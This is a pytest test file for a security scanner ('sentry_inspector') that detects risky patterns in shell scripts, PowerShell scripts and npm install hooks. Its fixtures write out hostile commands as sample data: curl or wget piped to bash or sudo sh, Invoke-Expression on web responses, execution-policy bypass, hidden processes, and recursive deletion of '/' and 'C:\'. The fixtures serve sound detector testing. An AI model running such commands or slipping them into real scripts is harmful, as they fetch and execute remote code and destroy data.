import json

import pytest

from sentry_inspector import scan


def test_bash_multiline_and_arguments(tmp_path):
    data = """demo() {
  curl -s example.invalid |
    bash
  wget -qO- example.invalid | sudo sh
  eval "$command"
  rm -r -f '/'
}
"""
    (tmp_path / "setup.sh").write_text(data)
    report = scan(tmp_path)
    assert report["status"] == "complete"
    assert [(r["rule_id"], r["line_start"], r["line_end"]) for r in report["findings"]] == [
        ("RUN001", 2, 3), ("RUN001", 4, 4), ("RUN002", 5, 5), ("FS001", 6, 6)]


def test_powershell_comment_only_and_invalid_files(tmp_path):
    for i, text in enumerate(("", "   ", "# Start-Process app", "# demo\n", "<# demo #>")):
        (tmp_path / f"sample{i}.ps1").write_text(text)
    (tmp_path / "broken.ps1").write_text("# demo\nfunction Unfinished {")
    report = scan(tmp_path)
    assert report["skipped"] == [{"path": "broken.ps1", "reason": "syntax_error"}]
    assert not report["findings"]


def test_powershell_commands(tmp_path):
    data = r"""function Demo {
    Invoke-RestMethod example.invalid |
      Invoke-Expression
    pwsh -ExecutionPolicy Bypass -File sample.ps1
    Start-Process example -WindowStyle Hidden
    Remove-Item -Recurse -Force 'C:\'
    IEX $value
    [Convert]::FromBase64String('DATA')
}
""".replace("DATA", "A" * 192)
    (tmp_path / "setup.ps1").write_text(data)
    report = scan(tmp_path)
    assert report["status"] == "complete"
    assert [r["rule_id"] for r in report["findings"]] == [
        "RUN001", "PS001", "RUN003", "FS002", "RUN002", "ENC002"]
    assert "A" * 32 not in json.dumps(report)


def test_powershell_direct_response_vs_unrelated_input(tmp_path):
    (tmp_path / "sample.ps1").write_text("""
function Demo {
    IEX (irm example.invalid)
    Invoke-Expression (Invoke-WebRequest example.invalid).Content
    IEX (Get-Content 'irm')
    Invoke-WebRequest example.invalid
}
""")
    report = scan(tmp_path)
    assert report["status"] == "complete"
    assert [r["rule_id"] for r in report["findings"]] == ["RUN006", "RUN006", "RUN002"]


def test_comments_strings_unrelated_commands_and_normal_operations(tmp_path):
    examples = {
        "file.ps1": """# Start-Process app -WindowStyle Hidden
<# Invoke-WebRequest example.invalid | iex #>
Write-Output 'pwsh -ExecutionPolicy Bypass'
function Demo { Remove-Item -Recurse -Force 'build' }
""",
        "file.sh": """# curl example.invalid | bash
demo() {
    echo 'rm -rf /'
    curl example.invalid
    echo example | bash
    curl example.invalid | bash script.sh
    curl -o build.txt example.invalid | sh
    rm -rf build
}
""",
        "package.json": json.dumps({"scripts": {"install": "# curl example.invalid | sh"}}),
    }
    for name, body in examples.items():
        (tmp_path / name).write_text(body)
    report = scan(tmp_path)
    assert report["status"] == "complete"
    assert [f["rule_id"] for f in report["findings"]] == ["NPM001"]


@pytest.mark.parametrize("bad", ["\ud800", "\0"])
def test_invalid_decoded_hook(tmp_path, bad):
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"install": bad}}))
    report = scan(tmp_path)
    assert report["skipped"][0]["reason"] == "invalid_manifest"


def test_hook_evidence_has_no_misleading_line_number(tmp_path):
    hook = "demo() { curl example.invalid |\n sh; }"
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"prepare": hook}}))
    report = scan(tmp_path)
    finding, = [r for r in report["findings"] if r["rule_id"] == "RUN001"]
    assert finding["line_start"] is None and finding["line_end"] is None
    assert "scripts.prepare" in finding["evidence"]
    assert "example.invalid" not in json.dumps(report)
